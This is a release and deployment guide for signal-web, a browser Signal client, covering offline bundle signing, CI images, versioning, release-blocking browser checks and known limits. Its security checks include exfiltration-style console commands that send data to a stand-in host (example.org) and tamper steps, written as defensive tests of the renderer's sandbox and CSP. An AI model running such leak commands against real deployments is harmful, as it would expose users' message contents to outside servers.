# Releasing and running signal-web

This guide is for the owner. A release has three parts: a **bundle** (`dist/`,
the code browsers run), a **signature** over its manifest (made offline, by you),
and an **OCI image** (relay + signed bundle) for a Raspberry Pi or any Linux host.
CI never holds the signing key. Running the image, its reverse proxy and pairing
it with the vault phone app: [DEPLOY.md](DEPLOY.md).

## 1. One-time setup

```sh
cargo run -p signer -- keygen keys/release   # prints the public key (base64)
git add keys/release.pub && git commit -m "keys: release public key"
```

Move `keys/release.key` offline and keep a backup (see `keys/README.md`). The
public key is compiled into every `sw.js`. Clients installed from it accept only
bundles signed by this key.

Allow GitHub Actions to publish packages: in the repository settings, set
*Actions → General → Workflow permissions* to allow `packages: write`. The
workflow requests it explicitly. The first push creates `ghcr.io/5v715/signal-web`,
**private**. Make the package public if the Pi pulls it without logging in
([DEPLOY.md, "Package visibility"](DEPLOY.md#package-visibility)).

The image CI publishes for every push to `main` needs no setup beyond that, but
a branch named `main` must exist: its `publish-image` job runs only for pushes
to `refs/heads/main` of `5V715/signal-web`.

### Vault dependency

signal-web uses the vault crates (`vault-proto`, `vault-client`,
`vault-mailbox`, and in tests `vault-server`, `vault-container`) from the
public repository `5V715/vault` as git dependencies pinned to one exact
commit: `[workspace.dependencies]` in `Cargo.toml` (`rev = "<full hash>"`,
never a branch or tag) and `Cargo.lock`. Cargo fetches them over plain https:
no credential is involved in CI, in the image build or on your machine. Job
`rust` fails unless all five crates name the same 40-character commit in
`Cargo.toml` and `Cargo.lock`.

- **Bump the rev:** push the new commit to `5V715/vault` and wait for its CI.
  Then, in signal-web, replace the `rev` of all five vault crates in
  `Cargo.toml` (one value, the full 40-character hash), run
  `cargo update -p vault-client -p vault-proto -p vault-mailbox -p vault-server -p vault-container`,
  and check that `Cargo.lock` now names the new hash and nothing else changed
  unexpectedly (`git diff Cargo.lock`). Run the gates (`cargo fmt --check`,
  `cargo clippy --workspace --all-targets -- -D warnings`,
  `cargo test --workspace`, the UI build and tests) and push; CI must be green
  including `wasm` and `image-smoke`.
- **The old deploy key.** While `5V715/vault` was private, CI fetched it with a
  read-only deploy key held in the secret `VAULT_DEPLOY_KEY`. Nothing uses it
  any more: delete the secret (*Settings → Secrets and variables → Actions* in
  `5V715/signal-web`) and the deploy key (*Settings → Deploy keys* in
  `5V715/vault`).

### Images from main

`ci` builds the image on every push and smoke-tests it (`image-smoke`: amd64,
started read-only as non-root with `--cap-drop ALL`, then
`scripts/image-smoke.mjs`: the page and its signed headers, every manifest file
byte for byte with the manifest signature verified by the service worker's own
code against the key pinned in `sw.js`, the origin check on `/tunnel` and
`/mailbox`, and a real two-party mailbox exchange; arm64 and arm/v7 are
cross-built). A push to `main` whose run passed in every job then publishes
`ghcr.io/5v715/signal-web:sha-<commit>` and moves `:main` to it if that commit
is still the tip (`publish-image`), and attests it (`attest-image`).

The bundle in those images is signed with a **throwaway key**: the `wasm` job
generates a key pair, builds the bundle with the public half pinned in `sw.js`,
signs it, and uploads only `dist/` and the public key as the artifact `bundle`
(two days); the private key stays in that job's temp directory and is never
uploaded. The owner's release key never enters CI, so these images are
**not** owner-signed releases and must not be mistaken for them: the package
name is the same, but the label `dev.silas.signal-web.bundle-signer` is
`ci-ephemeral` (releases: `owner`), and a browser that installed one build
cannot update to the next. Releases are built by `release.yml` from the
owner-signed `dist/`, not retagged from the `main` image.

## 2. Cut a release

1. Tag and push. The tag sets the manifest version, which must be higher than
   every earlier release. Clients refuse lower or equal versions.
   - `vN` gives version `N`, for example `v3` → `3`.
   - `vX.Y.Z` gives `X*1000000 + Y*1000 + Z` (Y and Z < 1000), for example
     `v1.2.3` → `1002003`.
   Do not mix the two schemes: `v4` after `v1.0.0` (= 1000000) would be refused.
   ```sh
   git tag v1 && git push origin v1
   ```
2. Wait for workflow **release / dist**. It runs `scripts/bundle.sh dist <version>`
   with the committed `keys/release.pub`. It uploads `dist/` as an artifact and
   pushes the tagged sources plus `dist/` to branch `release-dist/v1`. The job
   summary shows the sha256 of `dist/manifest.json`.
3. Sign offline, on the machine that holds the key:
   ```sh
   git fetch origin release-dist/v1
   git switch release-dist/v1
   sha256sum dist/manifest.json                 # compare with the job summary
   cargo run -p signer -- sign dist /path/to/release.key
   cargo run -p signer -- verify dist keys/release.pub   # prints OK
   git add -f dist/manifest.sig
   git commit -m "release v1: signature"
   git push origin release-dist/v1
   ```
   `signer sign` refuses a `manifest.json` that does not match the directory
   contents.
   **What you are signing:** the bundle CI built from the tag. Read
   `dist/manifest.json` before you sign it: the file list, the headers and the
   version. Builds are not guaranteed to be bit-for-bit reproducible
   (wasm-pack/rustc output), so to check CI's output, rebuild locally with
   `scripts/bundle.sh /tmp/dist <version>` and diff the two manifests. If they
   differ, find out why before you sign.
4. Your push runs workflow **release / image**. It checks:
   - the branch equals the tag plus `dist/` only;
   - `signer verify dist keys/release.pub` passes;
   - the manifest version matches the tag.
   It builds amd64 locally and runs the same smoke test as `ci` against it
   (with your key), then builds every supported platform (table below) with
   buildx and pushes `ghcr.io/5v715/signal-web:v1` with BuildKit provenance and
   a GitHub attestation. It also pushes `:latest`, but only if `v1` is
   the highest release tag, so rebuilding an old release does not move
   `:latest` back. The Dockerfile repeats `signer verify` in its own build
   stage, so an image never contains an unverified bundle. If the image build
   fails, rerun it with *Run workflow* and tag `v1` (manual dispatch). A manual
   dispatch for a branch without `dist/manifest.sig` fails.

To rebuild a tag's dist, delete the `release-dist/<tag>` branch and re-run the
`dist` job.

### Build locally

```sh
scripts/bundle.sh dist 1                                  # needs wasm-pack, node 22, cargo
cargo run -p signer -- sign dist keys/release.key
docker buildx build --platform linux/arm64 -t signal-web:local --load .
```

`keys/release.pub` must be the public key that signed `dist/` (the key pinned in
`dist/sw.js`). The Dockerfile fetches the relay's crates itself, over plain
https, and checks that trimming the workspace changed nothing in `Cargo.lock`
but the removal of unused entries. Pass `--build-arg BUNDLE_SIGNER=owner` for the
image label.

The Dockerfile builds only the relay. It cross-compiles a static musl binary with
**cargo-zigbuild** (zig as the linker; both pinned by version and sha256 in
`tools/release-requirements.txt`). All `RUN` steps execute on the build host, so
no QEMU is needed. The base image (`rust:1-bookworm`) and the Dockerfile
frontend are pinned by digest; CI posts a notice when upstream moved
(`image-smoke`), and the pins are updated on purpose, in a commit. The Dockerfile
copies the already-signed `dist/` and fails unless
`signer verify dist keys/release.pub` passes. The final image is `FROM scratch`:
`/relay`, `/srv/signal-web`, user `65532:65532`, port 8080.

| Docker platform | Rust target | Typical hosts |
|---|---|---|
| `linux/amd64` | `x86_64-unknown-linux-musl` | PCs, servers, most VPS |
| `linux/arm64` | `aarch64-unknown-linux-musl` | Raspberry Pi 3/4/5 and Zero 2 W (64-bit OS), ARM servers |
| `linux/arm/v7` | `armv7-unknown-linux-musleabihf` | Raspberry Pi 2/3/4/5 and Zero 2 W (32-bit OS) |

Not built: `linux/arm/v6` (Pi 1, Zero), `linux/386`, `linux/ppc64le`,
`linux/riscv64` and `linux/s390x`. A smaller matrix is what CI can build, test
and publish on every push (`arm/v6` and `riscv64` did cross-build cleanly in CI
before they were dropped; `386` and `ppc64le` were only ever built by a release).
One `case` line per platform in the Dockerfile and the platform lists in
`ci.yml` and `release.yml` bring one back. CI (`image-smoke`, on every
push) starts the `linux/amd64` image and cross-compiles `linux/arm64` and
`linux/arm/v7`; there is no QEMU, so the arm images are never run in CI.

## 3. Run the image

Moved to [DEPLOY.md](DEPLOY.md): getting and pinning the image, the reverse
proxy (Caddy, Traefik), the public origin and `RELAY_ALLOWED_ORIGINS`, every
relay environment variable, Raspberry Pi platforms, and using the deployment
with the vault phone app.

## 4. Release-blocking browser checks

The node tests run in node/linkedom and cannot show browser behaviour. Before a
release is announced, test it in current **Firefox, Chrome and Safari** against
the deployed HTTPS origin, starting from a fresh profile. Every item must pass.
If one fails, do not ship: fix it, or document the gap here and in the README.

**A. Install and integrity (service worker)**
1. Open the origin. "Verifying and installing…" appears, then the app loads.
   In DevTools → Application → Service Workers, `sw.js` is *activated*.
2. In DevTools → Network, reload. Every app request shows "from ServiceWorker"
   and nothing else goes to the network, except `/tunnel` and the background
   fetches `manifest.json` / `manifest.sig` / `sw.js`.
3. Response headers of `/` (served by the SW) equal `.headers.json` in the
   bundle: CSP, COOP, COEP, CORP, Referrer-Policy, Permissions-Policy and
   nosniff. In the console, `crossOriginIsolated === true`.
4. Tamper check: on a test deployment, change one byte of `shell.js` in
   `/srv/signal-web` (e.g. `docker cp`) without re-signing, and open a fresh
   profile. Installation must fail with the "could not be verified" message.
5. Tampered `sw.js` update: on a test deployment, replace `sw.js` with a
   modified copy and wait for the update check (or click *Update* in DevTools).
   The open app shows the integrity alert and refuses to unlock.
6. Downgrade: serve an older correctly signed release. The installed client keeps
   the newer one.
7. The worker's own requests are served by the service worker too: in the
   Network panel (or the worker's DevTools), `worker.js`, `protocol.js`,
   `worker-logic.js`, `core/signal_web_core.js`
   and `core/signal_web_core_bg.wasm` all show "from ServiceWorker".
8. Legitimate update N → N+1 with the app open: publish a correctly signed
   N+1. No integrity alert appears; the open tabs keep running N and switch
   to N+1 only after all signal-web tabs were closed and the app reopened
   (the footer shows the new version).
9. Open `/index.html` directly while installed, and Shift+Reload `/`, then
   reload normally. Each time the app appears; no reload loop, no stall on
   "Verifying and installing…".
10. Fresh install over DevTools "Slow 3G" through the Caddy reverse proxy
    completes (the large `signal_web_core_bg.wasm` is not cut off), and the
    app loads.

**B. CSP, Trusted Types, isolation**
11. The console shows no CSP violations during install, create/unlock, linking,
    receiving and sending. Warnings about unknown Permissions-Policy features or
    the `webrtc` directive are expected.
12. Trusted Types (Chrome): the renderer iframe mounts (policy
    `signal-web-srcdoc`), the core worker starts and `register('/sw.js')` works
    (policy `signal-web-script-url`). Then run
    `document.body.innerHTML = '<b>x</b>'` in the shell console. It must throw.
13. Worker + wasm under COOP/COEP: the core loads (no "could not load the core"
    error). `'wasm-unsafe-eval'` covers WebAssembly compilation.
    `connect-src 'self'` must allow the same-origin `wss://…/tunnel`
    (status pill connects).
14. The renderer CSP is enforced. In the renderer frame's console (pick the
    `about:srcdoc` context): `fetch('https://example.org')` and
    `new WebSocket('wss://example.org')` are blocked, and so is
    `new RTCPeerConnection()` where `webrtc 'block'` is supported.
    `document.createElement('script')` with inline text does not run.
15. **Renderer self-navigation (exfiltration).** Run
    `location.href = "https://example.org/?leak=1"` in the renderer frame's
    console. Pass: the navigation is blocked (CSP violation in the console) and
    the Network panel shows **no** request to example.org. Also try
    `location.href = "data:text/html,x"` and
    `window.open("https://example.org")`. The sandbox has no `allow-popups`, so
    the latter must fail.
    Record the result for each browser here. See "What `frame-src 'none'` does
    and does not cover" below.
16. The shell cannot be framed: an `<iframe src="https://your-origin/">` on
    another site stays empty (`frame-ancestors 'none'`).
17. `/tunnel` carries binary WebSocket frames only (DevTools → Network → the
    `/tunnel` request → Messages: no text frames), and the relay logs
    (`docker logs`) show hosts, ports and open/close events, never payload
    bytes or message content.

**C. Functional**
18. Create a passphrase, link from the phone by QR code, and receive a message.
    Send a message by button and by Enter. Open a link: the confirm dialog shows
    the full URL, and it opens with `noopener`. The renderer uses no `<form>`,
    because the sandbox lacks `allow-forms`.
19. A second tab shows "open in another tab" and does not connect.
20. Lock, reload, unlock: history is still there, and a wrong passphrase is
    rejected.
21. Lock while the QR code is shown, then unlock again: a new, working QR
    code appears. Scanning the *old* code on the phone links nothing (the
    phone reports an error or times out, no new linked device remains).
22. Unlink this browser from the phone (Settings → Linked devices): the app
    shows "This device was removed from your Signal account; local data was
    wiped." above "Create a passphrase", and DevTools → Application →
    IndexedDB holds no signal-web data.
23. Drop the network for 2 minutes (DevTools offline, or Wi-Fi off) while
    messages are sent to this account: the pill shows offline, then recovers
    by itself, and each message appears exactly once.
24. Leave the QR code open for more than 3 minutes, then scan: it links, or
    the screen clearly offers a new code and the retry works.
25. A message from a contact never seen before opens a new chat; reply works.
    A group chat shows no working composer ("Sending to groups arrives in a
    later version.").
26. Argon2id (64 MiB) create and unlock complete on a low-memory phone, in
    both Safari (iOS) and Chrome (Android), without the tab being killed.

### What `frame-src 'none'` does and does not cover

- **The renderer still loads.** It is an `iframe` whose document comes from
  `srcdoc`. Its URL is `about:srcdoc`, which browsers do not fetch, and current
  browsers do not apply `frame-src` to it. This is the reason check 15 asks
  first whether the renderer appears at all.
- **Self-navigation by a compromised renderer.** The `navigate-to` directive was
  removed from CSP, so no header can directly forbid a frame from navigating
  itself. Two policies could apply instead. A `srcdoc` document inherits the
  shell's policy, which includes `frame-src 'none'`. Its own meta CSP adds
  `default-src 'none'`, from which `frame-src` falls back. Which policy a browser
  checks for a frame's self-initiated navigation (the initiator's or the
  parent's) has varied between implementations and spec revisions. **We do not
  claim this is blocked until check 15 has passed in each browser.** If a browser
  lets it through, a compromised renderer can leak what it displays (message
  text it was sent, never keys) in a URL to an attacker's server. It still
  cannot reach the worker, the keys or the store.
- **Not affected by these directives:** popups and top-level navigation (blocked
  by the sandbox: no `allow-popups`, no `allow-top-navigation`), forms (no
  `allow-forms`, `form-action 'none'`), and network APIs in the renderer
  (`connect-src 'none'`).

## 5. Known limits

- **Trust on first use.** The first visit trusts whatever the server sends:
  `index.html`, `bootstrap.js` and `sw.js` with its pinned key. Signing protects
  installed clients, not the first load. Install from a network you trust.
  Optionally compare the key in `sw.js` (`RELEASE_PUBLIC_KEY_B64`) with
  `base64 keys/release.pub`.
- **`sw.js` is re-fetched by the browser** (at least every 24 h, and on
  navigations). A malicious server can replace it. The running app detects a
  waiting service worker whose script hash is not in the signed manifest. It
  then shows an alert and refuses to unlock, but it cannot stop the browser from
  installing the new worker. A browser extension would be needed to close this
  gap.
- **Shift+Reload** bypasses the service worker: the page comes unverified from
  the server. Our bootstrap and shell then do not start the app (the shell
  refuses to run uncontrolled); reload normally. A malicious server could of
  course serve different code to such a load, which is the TOFU limit again.
- **The relay sees metadata:** client IPs, timing, traffic volume and which
  Signal hosts you connect to. It never sees TLS plaintext, because TLS to
  Signal terminates in the browser's wasm core.
- **Identified sends in M1.** Messages are sent without sealed sender, so
  Signal's server sees the sender of each message. Sealed sender comes in M2.
- **No media in M1** (attachments, images, voice) and no group titles. Text only.
- `X-Content-Type-Options` in `.headers.json` is applied by the service worker.
  The relay always sets it itself and ignores the bundle's copy.
